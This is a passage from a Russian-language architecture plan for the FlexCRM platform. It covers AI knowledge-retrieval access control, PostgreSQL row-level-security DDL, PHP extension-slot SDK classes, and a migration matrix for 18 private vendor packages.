  - Инжест разделён на две очереди с backpressure: `knk-fast-text` (`< 64 KB`, SLA `< 3 с`) и `knk-heavy-ocr` (Python 3.12 Docling + Tesseract RU/EN, квоты `<= 50 MB`, `<= 150 стр`, семафор `max 2 concurrent OCR jobs per tenant`).
  - Сборка HNSW — строго вне транзакции через `CREATE INDEX CONCURRENTLY` на прямом коннекте `tenant_direct` с сессионным `SET maintenance_work_mem = '2GB'`.
  - На поисковых запросах обязательны: `SET LOCAL hnsw.iterative_scan = 'relaxed_order'; SET LOCAL hnsw.ef_search = 100; SET LOCAL hnsw.max_scan_tuples = 20000; SET LOCAL hnsw.scan_mem_multiplier = 2;`.
  - Отраслевые справочники `catalog_mounts` (СНиП/ГОСТ/ГЭСН/421/пр, НК РФ, гостиничные стандарты) хранятся физически один раз в разделяемой read-only схеме каталогов и монтируются к запросу только при наличии у пользователя соответствующего `AppSeat`.
- **Zero-Lag Live ACL & Silent Exclusion:**
  1. SQL Pre-Filter отсекает чанки по `company_id` и `coarse_partition_key` (`drive:<uuid>`, `pipeline:<uuid>`) с `hnsw.iterative_scan = 'relaxed_order'`.
  2. По top-40 кандидатам выполняется **онлайн батч-вызов Wire RPC** (`files.acl.evaluate_batch` / `crm.access.check_batch` / `messenger.threads.check_membership_batch`) до `GroundedAnswerService` и повторно внутри `DiscloseEvidenceTool` (**0 мс лага отзыва прав**).
  3. Недоступные чанки отбрасываются в режиме **silent exclusion** (ответ `EVIDENCE_NOT_FOUND`, неотличимый от несуществующего ID) + верификация `CitationValidator`.
- **152-ФЗ удаление (`ai.knowkit.purge_subject`):** идемпотентный Wire-эндпоинт в `modules/ai/KnowledgeRag/src/Presentation/Wire/KnowKitPurgeSubjectWireEndpoint.php` находит документы субъекта через GIN-индекс `ai.ai_rag_source_bindings.subject_contact_ids`, очищает чанки/дистилляты в `ai_knk`, стирает ключи и записи в `ai.ai_pii_map` и `ai_agt`, и фиксирует акт в `ai.ai_pii_erasure_journal` (2 ошибочных файла в `apps/feed` удаляются).

#### `OfficeAiBridge` (`vaulter-ai`, 4 барьера, 2 Wire-контракта в `apps/files`)
- **Новые внутренние Wire-эндпоинты в `apps/files`:**
  1. `files.documents.get_read_snapshot` — транзакционно проверяет `can_read` ($D_5$) и возвращает `{document_id, kind: "rich_text|sheet", base_revision, strict_profile: true, yjs_state_b64, plain_outline}`, а для бинарных PDF/DOCX/XLSX — ссылку на дистиллят `knk_document_id` из инжеста `v_outbox → KnowKit` (устраняет слепую зону `IndexText`).
  2. `files.documents.apply_proposal` — проверяет `can_suggest`/`can_edit`, сверяет `expected_base_revision` и `idempotency_key: "at1:..."`, валидирует схему узлов Yjs при `strict_profile = true` и записывает изменения **строго как предложения в `v_document_suggestions` (tracked changes)** без перезаписи основного тела документа.
- **4 обязательных runtime-барьера (включая `ResumeOfficeRun`):**
  1. *Entitlement & AppSeat Barrier:* слот `feature:office_ai` в `Tariffler` + `AppSeat` + отсутствие per-tenant kill-switch в Redis.
  2. *Snapshot ACL & Taint Barrier:* живой вызов `files.documents.get_read_snapshot` + маркировка в `Phase::ContextData` как `UNTRUSTED_INTERNAL_TEXT`.
  3. *Delegation TTL & Metering Barrier:* активная запись в `ai.v_ai_run_delegations` (`TTL <= 900s`, `revoked_at IS NULL`, совпадение `host_scope_hash` и `policy_epoch`) + CAS-резерв в `ControLLM`.
  4. *Proposal Commit & Strict Yjs Barrier:* `ApprovedCommandContextResolver` → `files.documents.apply_proposal`.
- **Realtime-доставка:** блокирующий PHP-FPM SSE + `PostgreSQL LISTEN/NOTIFY` (несовместимый с PgBouncer `transaction mode`) заменяется публикацией в Redis Streams с вычиткой в **Centrifugo v6** (`history_size: 256, history_ttl: "300s", force_recovery: true`; см. разбор конфликта с Reverb в Части 3).

#### PostgreSQL 19 DDL: `ai.v_ai_run_delegations` и `ai.ai_rag_source_bindings`

```sql
CREATE TABLE IF NOT EXISTS ai.v_ai_run_delegations (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    office_run_id uuid NOT NULL,
    document_id uuid NOT NULL,
    base_document_revision bigint NOT NULL CHECK (base_document_revision >= 0),
    actor_id uuid NOT NULL,
    active_role_id uuid NOT NULL,
    granted_app_seats text[] NOT NULL DEFAULT '{}',
    allowed_office_ops text[] NOT NULL
        CHECK (allowed_office_ops <@ ARRAY['office.search','office.read','office.describe','office.prepare','office.commit']),
    host_scope_hash char(64) NOT NULL,
    policy_epoch_at_issue bigint NOT NULL CHECK (policy_epoch_at_issue >= 1),
    created_at timestamptz NOT NULL DEFAULT clock_timestamp(),
    expires_at timestamptz NOT NULL,
    consumed_at timestamptz,
    revoked_at timestamptz,

    CONSTRAINT chk_v_ai_delegation_max_ttl
        CHECK (expires_at > created_at AND expires_at <= created_at + interval '900 seconds')
);

CREATE INDEX IF NOT EXISTS idx_v_ai_delegations_active_lookup
    ON ai.v_ai_run_delegations (company_id, office_run_id, document_id)
    WHERE revoked_at IS NULL AND consumed_at IS NULL;

ALTER TABLE ai.v_ai_run_delegations ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.v_ai_run_delegations FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS v_ai_delegations_company_isolation ON ai.v_ai_run_delegations;
CREATE POLICY v_ai_delegations_company_isolation ON ai.v_ai_run_delegations
    AS RESTRICTIVE FOR ALL TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid));

CREATE TABLE IF NOT EXISTS ai.ai_rag_source_bindings (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    knk_document_id uuid NOT NULL,
    source_cell varchar(24) NOT NULL CHECK (source_cell IN ('files', 'crm', 'messenger', 'feed')),
    source_entity_type varchar(48) NOT NULL,
    source_entity_id uuid NOT NULL,
    source_version_hash char(64) NOT NULL,
    coarse_partition_key varchar(96) NOT NULL,
    source_trust_tier varchar(32) NOT NULL
        CHECK (source_trust_tier IN ('INTERNAL_STRUCTURED', 'UNTRUSTED_INTERNAL_TEXT', 'UNTRUSTED_EXTERNAL')),
    subject_contact_ids uuid[] NOT NULL DEFAULT '{}',
    indexed_at timestamptz NOT NULL DEFAULT clock_timestamp(),
    tombstoned_at timestamptz,

    CONSTRAINT uq_ai_rag_binding_source UNIQUE (company_id, source_cell, source_entity_type, source_entity_id),
    CONSTRAINT uq_ai_rag_binding_knk UNIQUE (company_id, knk_document_id)
);

CREATE INDEX IF NOT EXISTS idx_ai_rag_bindings_partition
    ON ai.ai_rag_source_bindings (company_id, coarse_partition_key) WHERE tombstoned_at IS NULL;
CREATE INDEX IF NOT EXISTS idx_ai_rag_bindings_subjects_gin
    ON ai.ai_rag_source_bindings USING gin (subject_contact_ids);

ALTER TABLE ai.ai_rag_source_bindings ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.ai_rag_source_bindings FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS ai_rag_bindings_company_isolation ON ai.ai_rag_source_bindings;
CREATE POLICY ai_rag_bindings_company_isolation ON ai.ai_rag_source_bindings
    AS RESTRICTIVE FOR ALL TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid));

GRANT SELECT, INSERT, UPDATE, DELETE ON ai.v_ai_run_delegations, ai.ai_rag_source_bindings TO ai_gateway_runtime, ai_gateway_worker;
```

#### Карта 166 таблиц в 4 схемах `acc_<hex>` и исправление миграций (`TenantMigrationGuard`)
- **Единый пул по роли (Вариант C):** DDL гоняется через прямой коннект `tenant_direct` от `ai_schema_owner` (`NOLOGIN`), валидируемый классом `TenantMigrationGuard` (`ALLOWED_DB_REGEX = '/^(?:acc_[0-9a-f]{8,64}|template_flexcrm_v\d+)$/'`); HTTP/MCP-воркеры используют один пул PgBouncer `tenant` под ролью `ai_gateway_runtime` (`LOGIN NOBYPASSRLS`) + логический алиас `tenant_ai_pxm` на тот же пул; фоновые воркеры — `tenant_worker` под `ai_gateway_worker` (`LOGIN NOBYPASSRLS`). Все SQL VIEW обязаны иметь `WITH (security_invoker = true)`.
- **Распределение 166 таблиц внутри `acc_<hex>` (все с `ENABLE + FORCE RLS`):**
  - `ai` (**25 таблиц**): `ai_llm_dispatch_guards`, `ai_pii_map`, `ai_pii_erasure_journal` (append-only), `ai_rag_source_bindings`, `v_ai_run_delegations` + 20 таблиц `v_ai_*` (`vaulter-ai`).
  - `ai_agt` (**45 таблиц**): 33 таблицы ядра `AgenTools` (`action_journal` строго append-only), 8 таблиц `platform-chatom`, 4 таблицы `platform-knowledge`.
  - `ai_knk` (**64 таблицы**): источники, версии, дистилляты R0/R1/R2, чанки `halfvec(1024)` + GIN `tsvector`, `catalog_mounts`, кэши `CitationValidator` (`ai_gateway_runtime` имеет строго `SELECT`).
  - `ai_pxm` (**32 таблицы**): `pxm_*` SSRF-политики, очереди и квитанции вебхуков/ЭДО (`ai_gateway_runtime` — только `SELECT, INSERT`).
  - *Вне `acc_<hex>`:* `cllm_*` + `trf_*` живут в `flexcrm_control` (`apps/central`); 15 таблиц пула провайдеров/PAMWS-квот — в служебной БД сайдкара `AgentHub`.

---

## ЧАСТЬ 2. СТРАТЕГИЯ КОНВЕРГЕНЦИИ 18 ПАКЕТОВ `.private-vendor/*` И CORE SDK

### 2.1. Правила изоляции Anti-Corruption Layer (ACL) и Deptrac `VendorDomainPackages`

1. **Закон слоя `VendorDomainPackages` (Deptrac 3.0+ `--fail-on-uncovered`):** любой прямой `use` пространств имён из `.private-vendor/*` (`AxiomaSoft\*`, `Tenant\*`, `AzGuard\*`, `Tariffler\*`, `Billium\*`, `Commerz\*`, `ControLlm\*`, `KnowKit\*`, `AgentTools\*`, `Proxyma\*`, `Vaulter\*`, `Chatom\*`, `SocKit\*`) разрешён **исключительно в каталоге `Infrastructure/` модуля-владельца** (`0` импортов в `Domain`, `Application`, `Contracts`).
2. **Прецедентно-ориентированные порты (Вариант C):** порты в `Contracts` / `Application` описываются в терминах бизнес-сценариев хоста на плоских PHP 8.6 `readonly` DTO и скалярах (`< 0.5 мс` оверхеда на запрос в PHP-FPM без глубокого клонирования графов моделей вендора).
3. **Нейтральность шасси S17:** в `packages/*` запрещены любые продуктовые и вендорные утечки (`flexcrm`, `vaulter`, `proxyma`, `smeta`, `deal`), а все используемые пакеты обязаны быть явно объявлены в собственном `composer.json` пакета (нулевой допуск к shadow/unused зависимостям по `shipmonk/composer-dependency-analyser`).

---

### 2.2. 7 декларативных точек расширения `Packman` и AOT-компиляция в OPcache (`~0.37 мс`)

Для соблюдения бюджета старта `< 15 мс` в PHP-FPM при масштабе 37 модулей/вертикалей и 1 327 контрибуций отвергаются runtime-рефлексия (`~35.71 мс`) и JSON/Redis с жадной гидратацией (`~6.95 мс, O(N)`). Применяется **AOT-компиляция (`php artisan core:packman:compile` → `Packages\CoreSdk\Infrastructure\Packman\PackmanExtensionCompiler`)** в иммутабельный файл `bootstrap/cache/packman_registry.php`:
- Чтение статического массива из interned-памяти OPcache (`0.04 мс`) + `O(1)` поиск по ключу (`0.08 мс`) + ленивая инстанциация `LazySlotServiceLocator` только вызванного обработчика (`0.25 мс`) = **`~0.37 мс`**.
- Для 100% совместимости `packages/core-sdk` с **FlexCMS, CoreX и AiFina** (S17) имена слотов параметризуются через `host_slot_prefix` (`'flexcrm'` в конфиге FlexCRM), порождая 7 канонических слотов без строки `'flexcrm'` в исходниках `packages/core-sdk`, при жёстком ассерте `packman.schema.auto_load_migrations === false` (S21).

```php
<?php

declare(strict_types=1);

namespace Axioma\CoreSdk\Extension;

use SortDirection;
use Time\Duration;

enum ExtensionSlot: string
{
    case Module      = 'module';      // 1. flexcrm.module
    case Vertical    = 'vertical';    // 2. flexcrm.vertical
    case Permissions = 'permissions'; // 3. flexcrm.permissions
    case Settings    = 'settings';    // 4. flexcrm.settings
    case Entities    = 'entities';    // 5. flexcrm.entities
    case Operations  = 'operations';  // 6. flexcrm.operations
    case Panels      = 'panels';      // 7. flexcrm.panels

    public function id(string $hostPrefix): string { return "{$hostPrefix}.{$this->value}"; }
}

/** 1. flexcrm.module — регистрация модулей ядра поверх packman-modules и packman-schema */
final readonly class ModuleManifest
{
    public bool $autoLoadMigrations = false; // Жёсткий инвариант S21 (PHP 8.6 readonly default)

    /** @param list<string> $dependsOnModules @param list<string> $explicitMigrationPaths */
    public function __construct(
        public string $moduleId,
        public string $cell,
        public string $version,
        public string $schemaPlane = 'tenant', // 'tenant' (acc_<hex>) | 'control' (flexcrm_control) | 'stateless'
        public array $dependsOnModules = [],
        public array $explicitMigrationPaths = [],
    ) {}
}
interface ModuleManifestContributor { public static function moduleManifest(): ModuleManifest; }

/** 2. flexcrm.vertical — чистая композиция отраслевых приложений СТРОГО БЕЗ extends ExtensionPlugin */
final readonly class VerticalHost
{
    /** @param list<string> $requiredCoreModules @param list<class-string> $slotContributors */
    public function __construct(
        public string $verticalKey,      // 'construction', 'hospitality', 'accounting', 'clinics', 'logistics'
        public string $seatPoolSlotKey,  // Ключ пула мест в Tariffler: 'seat_pool:construction'
        public string $titleTranslationKey,
        public string $version,
        public array $requiredCoreModules = [],
        public array $slotContributors = [],
        public bool $requiresAssignedSeat = true,
    ) {}
}
interface VerticalHostContributor { public static function verticalHost(): VerticalHost; }

/** 3. flexcrm.permissions — каталог прав для AzGuard с привязкой к пулу AppSeat */
final readonly class PermissionEntry
{
    /** @param list<string> $allowedScopes */
    public function __construct(
        public string $permissionKey,
        public string $moduleId,
        public array $allowedScopes = ['own', 'department', 'all'],
        public ?string $requiredSeatPoolSlotKey = null,
        public bool $highSensitivityAudit = false,
    ) {}
}
interface PermissionCatalogContributor { /** @return list<PermissionEntry> */ public static function permissions(): array; }

/** 4. flexcrm.settings — схемы настроек Core Settings SDK */
final readonly class SettingsSchemaDefinition
{
    /** @param array<string, mixed> $jsonSchema */
    public function __construct(
        public string $settingsNamespace,
        public int $schemaVersion,
        public array $jsonSchema,
        public array $defaultValues = [],
        public string $viewPermission = '',
        public string $managePermission = '',
        public bool $secretEncrypted = false,
    ) {}
}
interface ModuleSettingsContributor { /** @return list<SettingsSchemaDefinition> */ public static function settingsSchemas(): array; }

/** 5. flexcrm.entities — Core Entity Registry (универсальная привязка Vaulter/Chatom/SocKit/Audit/RAG) */
enum UniversalEntityBinding: string
{
    case Files = 'files'; case Messenger = 'messenger'; case Feed = 'feed'; case Audit = 'audit'; case RagIndex = 'rag_index';
}
final readonly class EntityTypeDefinition
{
    /** @param list<UniversalEntityBinding> $bindings */
    public function __construct(
        public string $entityType,
        public string $ownerCell,
        public string $summaryLookupOperationId,
        public array $bindings = [UniversalEntityBinding::Files, UniversalEntityBinding::Messenger, UniversalEntityBinding::Feed, UniversalEntityBinding::Audit],
        public SortDirection $activitySort = SortDirection::Descending,
    ) {}
}
interface EntityTypeContributor { /** @return list<EntityTypeDefinition> */ public static function entityTypes(): array; }

/** 6. flexcrm.operations — единый контракт операции для REST + Wire + MCP + AgenTools */
final readonly class McpToolGovernance
{
    public string $mcpTargetProfile = '2026-03-26';
    public int $normalizedCacheTtlSeconds;

    public function __construct(
        public bool $readOnly = false,
        public bool $destructive = false,
        public bool $idempotent = false,
        public bool $openWorld = false,
        public bool $requiresHumanConfirmation = false,
        int $listCacheTtlSeconds = 300,
    ) {
        $this->normalizedCacheTtlSeconds = clamp($listCacheTtlSeconds, 0, 86_400);
    }

    public function cacheDuration(): Duration { return Duration::fromSeconds($this->normalizedCacheTtlSeconds); }
}

final readonly class OperationDefinition
{
    /**
     * @param class-string $handlerClass
     * @param array<string, mixed> $inputSchema
     * @param array<string, mixed> $outputSchema
     * @param list<'rest'|'wire'|'mcp'|'agentools'> $exposedSurfaces
     */
    public function __construct(
        public string $operationId,
        public string $description,
        public string $handlerClass,
        public string $requiredPermission,
        public array $inputSchema,
        public array $outputSchema,
        public McpToolGovernance $mcpGovernance = new McpToolGovernance(),
        public array $exposedSurfaces = ['rest', 'wire', 'mcp', 'agentools'],
        public string $httpMethod = 'POST',
        public ?string $httpRoutePattern = null,
    ) {}
}
interface OperationContributor { /** @return list<OperationDefinition> */ public static function operations(): array; }

/** 7. flexcrm.panels — декларативные UI-слоты и SavedViews поверх packman-panels */
final readonly class PanelDefinition
{
    public int $clampedPriority;

    /** @param array<string, mixed> $defaultViewConfig */
    public function __construct(
        public string $panelId,
        public string $slotMountTarget,
        public string $uiRendererKey,
        public ?string $boundEntityType = null,
        int $priority = 100,
        public bool $supportsSavedViews = false,
        public array $defaultViewConfig = [],
    ) {
        $this->clampedPriority = clamp($priority, 1, 1_000);
    }
}
interface PanelSlotContributor { /** @return list<PanelDefinition> */ public static function panels(): array; }
```

---

### 2.3. Матрица владения, очистки и интеграции всех 18 пакетов `.private-vendor/*`

**Межклеточный обмен тарифами и квотами на горячем пути (Вариант C):** `apps/central` публикует в Redis подписанный **Ed25519 снапшот слотов `Tariffler`** (TTL 300s + мгновенная инвалидация по событиям `Billium`/`Tariffler`), благодаря чему `crm`, `files` и `ai` проверяют `AppSeat` локально за `< 0.3 мс` без сетевого вызова в `central` и без шаринга БД `flexcrm_control`. При возврате/чарджбэке `RefundFreezeListener` в `SaasBilling` замораживает неоплаченные слоты в read-only и перевыпускает снапшот.

| № | Пакет `.private-vendor/*` | Разрешённые клетки (`allowed_consumers`) и модуль-владелец | Вычищается из / Устраняемые утечки | Порт в FlexCRM (`Contracts`/`Application`) | Действие в хост-адаптере FlexCRM + SPI Contract Test |
|---|---|---|---|---|---|
| 1 | `packman` (`-modules`, `-panels`, `-plugins`, `-schema`) | `packages/core-sdk` → все 6 `apps/*` (`Infrastructure/Packman`) | Самописные реестры модулей/прав/панелей; `extends ExtensionPlugin` в вертикалях | 7 `*Contributor` интерфейсов, `SlotRegistryPort` | Свести всё в `PackmanExtensionCompiler` (AOT `~0.37ms`, S21 `auto_load_migrations=false`). `PackmanSlotCompilationSpiTest`. |
| 2 | `tenant` (`-laravel`, `-postgres`) | `packages/runtime` → все 6 `apps/*` (`Infrastructure/Tenancy`) | Shadow import `Tenant\` без `composer.json` и поле `vaulterHostUuid` в `TenantRefBridge.php` (S17!) | `TenantContextPort`, `AccountId`, `ExtensionScopeRef` | Явно объявить в `packages/runtime/composer.json`; заменить `vaulterHostUuid` на нейтральный `extensionRef(string $key)`. `TenantContextAndRlsSpiTest`. |
| 3 | `azguard` (`-audit`, `-scopes`) | `apps/crm`, `apps/files` (+ локальные гейты клеток в `*/Infrastructure/Authorization`) | Разрозненные каталоги прав вне SDK | `AuthorizationGatePort`, `ScopeCriteriaPort`, `PermissionCatalogContributor` | Загрузка прав из слота `flexcrm.permissions` + хост-условие `AppSeatRestrictionEvaluator` поверх Ed25519 снапшота `Tariffler`. `AzGuardPermissionAndSeatGateSpiTest`. |
| 4 | `tariffler` (`-quotas`, `-sponsorship`) | `apps/central` (`modules/central/Entitlements/Infrastructure`) | Хардкод 3 фиксированных тиров | `EntitlementPlanPort`, `AppSeatPoolPort`, `SignedSnapshotPublisherPort` | Модульный конструктор: базовый пул сотрудников + слоты `seat_pool:<vertical>` в `trf_quotas` / битемпоральных `trf_assignments`. `TarifflerSeatPoolAndSnapshotSpiTest`. |
| 5 | `billium` (`-contracts`, `-core`) | **`apps/central`** (`modules/central/SaasBilling/Infrastructure`) | **Спящий (0 prod), грязный worktree**; заглушка `pre_billing_stub` | `SaasSubscriptionPort`, `InvoicePort`, `FiscalDocumentPort` | Очистить worktree; удалить `pre_billing_stub`; поднять `SaasBilling` (прорация per-app seats с `lockForNoKeyUpdate()`, 54-ФЗ/УПД, AR→GL, `RefundFreezeListener`). `BilliumSaasBillingLifecycleSpiTest`. |
| 6 | `commerz` (`commerz*`) | `apps/central` (`SaasBilling`) + `apps/crm` (`modules/crm/TenantCommerce`) | **0 в `central`, грязный worktree** | `SaasCartPricingPort` (`central`), `B2bQuoteOrderPort` (`crm`) | Очистить worktree; `CommerzSaasQuoteAdapter` на целых `MoneyAmount` (0 float) в `central` + B2B КП/заказы в `crm`. `CommerzPricingAndB2bQuoteSpiTest`. |
| 7 | `controllm` (`controllm*`) | **`apps/central`** (`modules/central/AiMetering`) + Wire-клиент в `apps/ai` | **Спящий в `central` (0), грязный worktree** | `AiMeteringLedgerPort` (`central`), `TokenBudgetReservationPort` (`ai`) | Очистить worktree; развернуть `modules/central/AiMetering` (15-state ledger в `flexcrm_control`, Ed25519 rate cards, `OutputClampingCalculator`) и замкнуть с `ControLlmWireMeteringAdapter` в `apps/ai`. `ControLlmLedgerAndClampingSpiTest`. |
| 8 | `knowkit` (`knowkit/*`, `mcp-bridge`) | **`apps/ai`** (`modules/ai/{KnowledgeRag,McpHub}/Infrastructure`) | **Вычистить 2 ошибочных файла из `apps/feed` + удалить из `apps/feed/composer.json`!** | `GroundedKnowledgePort`, `CatalogMountPort`, `StatelessMcpGatewayPort` | Поднять `KnowledgeRag` (`halfvec(1024)`, R0/R1/R2, `catalog_mounts`, `ai.knowkit.purge_subject`) и `McpHub` (`StatelessMcpServer`). `KnowKitAclRagAndStatelessMcpSpiTest`. |
| 9 | `agentools-platform` (7 пакетов `agentools/*`) | **`apps/ai`** (`modules/ai/AgentRuntime/Infrastructure`) | **Удалить `agentools/sdk` из `apps/files/composer.json`!** Удалить `EducationApi.php` | `AgentTurnRunnerPort`, `HitlApprovalPort`, `CanonicalToolPort` | Включить все 7 пакетов в `AgentRuntime` (`BoundaryGuard`, `DisclosurePolicy`, `IdempotencyCoordinator` `at1:`, `ConfirmationService`, `ToolPort`). `AgenToolsHitlAndJcsSpiTest`. |
| 10 | `agenthub` (Rust sidecar) | **`apps/ai`** (`modules/ai/AgentRuntime/Infrastructure/AgentHub`) | Спящий (0 PHP-адаптеров) | `MeteredModelTransport` / `ModelInferenceTransportPort`, `SmetaSandboxValidatorPort` | Реализовать `AgentHubMeteredModelTransport` (PAMWS квоты) и `AgentHubSmetaValidatorClient` (`bwrap` песочница для смет 421/пр). `AgentHubSidecarProtocolSpiTest`. |
| 11 | `proxyma` (`proxyma-core`) | `apps/ai` (`ExternalEgress`) + `apps/messenger` (`Infrastructure`) | **В `apps/messenger` переименовать порт `ProxymaEgress` → `SafeWebhookEgressPort`** | `SafeWebhookEgressPort` | Убрать имя вендора из Application/Domain мессенджера; починить миграцию схемы `ai_pxm` в `apps/ai`. `ProxymaSsrfProtectionSpiTest`. |
| 12 | `vaulter` (ядро DMS) | **`apps/files`** (`Infrastructure/Vaulter`) | **В `apps/messenger` заменить доменный VO `VaulterPointer` → `FileAttachmentRef`** | `FileNodeStoragePort`, `TusUploadPort`, `LegalHoldPort` | Дописать оставшиеся 9 из 13 Wire-операций в `flexcrm.operations` (вкл. `get_read_snapshot`, `apply_proposal`, `acl.evaluate_batch`). `VaulterStorageAndWireSpiTest`. |
| 13 | `vaulter-collaboration` | **`apps/files`** (`Infrastructure/Collaboration`) | Нет | `DocumentCollabSessionPort` | Завершить выдачу ключей сессий Hocuspocus/Yjs (`strict_profile = true`) под ACL узлов. `VaulterCollabStrictSessionSpiTest`. |
| 14 | `vaulter-editor-pro` | **`apps/files`** (`Infrastructure/EditorPro`) | Нет | `DocxExchangePort`, `TrackedReviewPort` | Вывести операции импорта/экспорта DOCX, комментариев и `v_document_suggestions` в `flexcrm.operations`. `VaulterDocxAndSuggestionsSpiTest`. |
| 15 | `vaulter-sheets` | **`apps/files`** (`Infrastructure/Sheets`) | Нет | `SpreadsheetRuntimePort` | Завершить Wire-обвязку таблиц Univer OSS под общим ACL `apps/files`. `VaulterSheetsWorkbookAclSpiTest`. |
| 16 | `vaulter-ai` | `apps/files` (`Infrastructure/OfficeAi`) + **`apps/ai`** (`OfficeAiBridge/Infrastructure`) | **Отказ от `PG LISTEN/NOTIFY`** (ломается за PgBouncer `transaction mode`) | `OfficeSuggestionBridgePort`, `AiRunDelegationPort` | Поднять `OfficeAiBridge` (4 барьера, `v_ai_run_delegations` `TTL <= 900s`, `security_invoker = true`), доставка через Redis Streams → Centrifugo v6. `VaulterAiDelegationAndWakeupSpiTest`. |
| 17 | `chatom` (4 пакета `chatom*`) | **`apps/messenger` (СТРОГО ЕДИНСТВЕННЫЙ ВЛАДЕЛЕЦ!)** | **Полностью удалить все 4 пакета `axiomasoft/chatom*`, `ChatomFeedStore` и `PgErasureContent` из `apps/feed`!** | `ChatSpacePort`, `ThreadMessagingPort`, `OmnichannelInboxPort` | Изолировать Spaces/треды/омниканал в `apps/messenger`; принимать AI-блоки через Wire `messenger.messages.append_structured_blocks`. `ChatomSpacesAndOmnichannelSpiTest`. |
| 18 | `sockit` (`sockit*`) | **`apps/feed` (СТРОГО ЕДИНСТВЕННЫЙ ВЛАДЕЛЕЦ!)** | Конкуренция с `ChatomFeedStore` в `apps/feed` | `SocialFeedStreamPort`, `MandatoryNoticePort`, `FeedErasurePort` | Сделать `SocKit` единственным хранилищем постов/реакций/объявлений в `apps/feed` + `SocKitContentErasureAdapter`. `SocKitStreamAndErasureSpiTest`. |

---

### 2.4. Реестр 100% нейтральных Upstream-PR (совместимых с CoreX, FlexCMS, AiFina) vs Host Adapters

**Главное правило границы:** в `.private-vendor/*` запрещено вносить понятия CRM-вертикалей, 152-ФЗ РФ `ai_pii_map`, `company_id` или строительных смет. Доработка ядра `azguard` **не требуется** (гейт `AppSeat` реализуется хост-предикатом в `Infrastructure`).

| ID / Приоритет | Репозиторий `.private-vendor/*` | 100% нейтральный Upstream-PR (переиспользуется в FlexCMS / CoreX / AiFina) | Что остаётся в Хост-адаптере FlexCRM (или фолбэк до релиза PR) |
|---|---|---|---|
| **P0 — PR-01** | `agentools-platform` | 1) Удалить чужеродный `Host/EducationApi.php`; 2) Добавить универсальный `OpenAiCompatibleModelTransport` (настраиваемые endpoint/headers); 3) Обновить `composer.json` под `php: ^8.3`, `illuminate/*: ^12.0 \| ^13.0` и убрать депрекации PHP 8.6 (`spl_object_hash` → `spl_object_id`, `return` в `finally`). | Хост-декоратор `AgentHubMeteredModelTransport` (связка с `ai_pii_map`, `ControLlmWireMeteringAdapter` CAS и `ReceiptStore`), `StrictHitlGateAuthorizer` и Taint Gate. |
| **P0 — PR-02** | `knowkit` (`mcp-bridge` + векторное ядро) | 1) Расширить `StatelessMcpServer` композицией с внешним `CanonicalToolRegistry` (`McpToolCatalogLayer`, заголовки `Mcp-Method`/`Mcp-Name`, `InputRequiredResult`, `ttlMs`/`cacheScope`); 2) Поддержка `halfvec` (`halfvec_cosine_ops` до 4 000 dim) и транзакционных `SET LOCAL hnsw.iterative_scan = 'relaxed_order'`, `ef_search`, `max_scan_tuples`. | `DynamicToolsetCatalog` (5D-сужение, 8 Pinned Meta-Tools, Boundary-Free & No-Float), онлайн батч Wire ACL (`files.acl.evaluate_batch`) и `ai.knowkit.purge_subject`. |
| **P0 — PR-03** | `vaulter-ai` | 1) Выделить нейтральный порт `ChatEventWakeup` (драйверы Redis Streams / Reverb / Centrifugo) и отключить жёсткий `PG LISTEN/NOTIFY`; 2) Ограничить `v_ai_run_delegations` потолком `TTL <= 900s` (`clamp($ttl, 1, 900)`) и выставить `WITH (security_invoker = true)` на SQL VIEW; 3) Порт `TenantAiActivationGate`. | 4 runtime-барьера `OfficeAiBridge` в `apps/ai`, публикация в Redis Streams → Centrifugo v6 и 2 Wire-операции в `apps/files` (`get_read_snapshot`, `apply_proposal`). |
| **P1 — PR-04** | `tariffler` (`tariffler-quotas`) | Атомарная команда `transferSeat(SlotKey $slot, SubjectId $from, SubjectId $to, DateTimeImmutable $at)` с пессимистической блокировкой строки квоты пула `FOR NO KEY UPDATE` (закрытие старого и открытие нового интервала в `trf_assignments` без гонок). | Маппинг отраслевых пулов `seat_pool:<vertical>`, публикатор Ed25519 снапшотов в Redis и `AppSeatRestrictionEvaluator` в клетках. |
| **P1 — PR-05** | `billium` + `commerz` | Стандартизировать в `billium-contracts` и калькуляторе `commerz` котировки и подневную/посекундную прорацию строго на целочисленном VO `MoneyAmount` (`0` float, детерминированное распределение остатка копеек) + нейтральные DTO первичных документов РФ (54-ФЗ, Акт, УПД). | Модуль `modules/central/SaasBilling`, сборка продуктовых корзин мест FlexCRM и `RefundFreezeListener`. |
| **P1 — PR-06** | `tenant` (`v1.x` → `v2.0`) | 1) Устранить депрекации PHP 8.6 (`spl_object_hash` → `spl_object_id`, совместимость с `session.use_strict_mode = 1`); 2) В `SafeTenantRuntime` v2 убрать мутабельный глобальный стейт и перейти на параметризованный `SELECT set_config('app.tenant_id', $1, true)` вместо некорректного с биндами `SET LOCAL app.tenant_id = $1`. | В `packages/runtime` выставлять оба локальных GUC (`app.tenant_id` и `app.company_id`) для L1/L2 изоляции внутри `acc_<hex>`. |
| **P2 — PR-07** | `packman` (`0.1.2` → `0.2.0`) | Штатный `CompiledManifestExporter` в статический массив OPcache при неизменном дефолте `schema.auto_load_migrations = false`. | До выхода `0.2.0` работает нейтральный `PackmanAotCompiler` в `packages/core-sdk` (уже общий для FlexCRM и FlexCMS). |

---

### 2.5. Очистка грязных worktree, `private-packages.json`, Composer Governance и риски PHP 8.6

#### Регламент очистки и детерминированной синхронизации
1. **Исправление `architecture/manifests/private-packages.json`:**
   - В строке 2 заменить сломанный путь `"$schema": "../../../architecture/schemas/private-packages.schema.json"` (выходящий за пределы корня монорепо!) на точный `"$schema": "../schemas/private-packages.schema.json"`.
   - В самой схеме `private-packages.schema.json` зафиксировать `"worktree_clean": { "const": true }`.
2. **Очистка 3 грязных worktree (`billium` :390, `commerz` :525, `controllm` :589):**
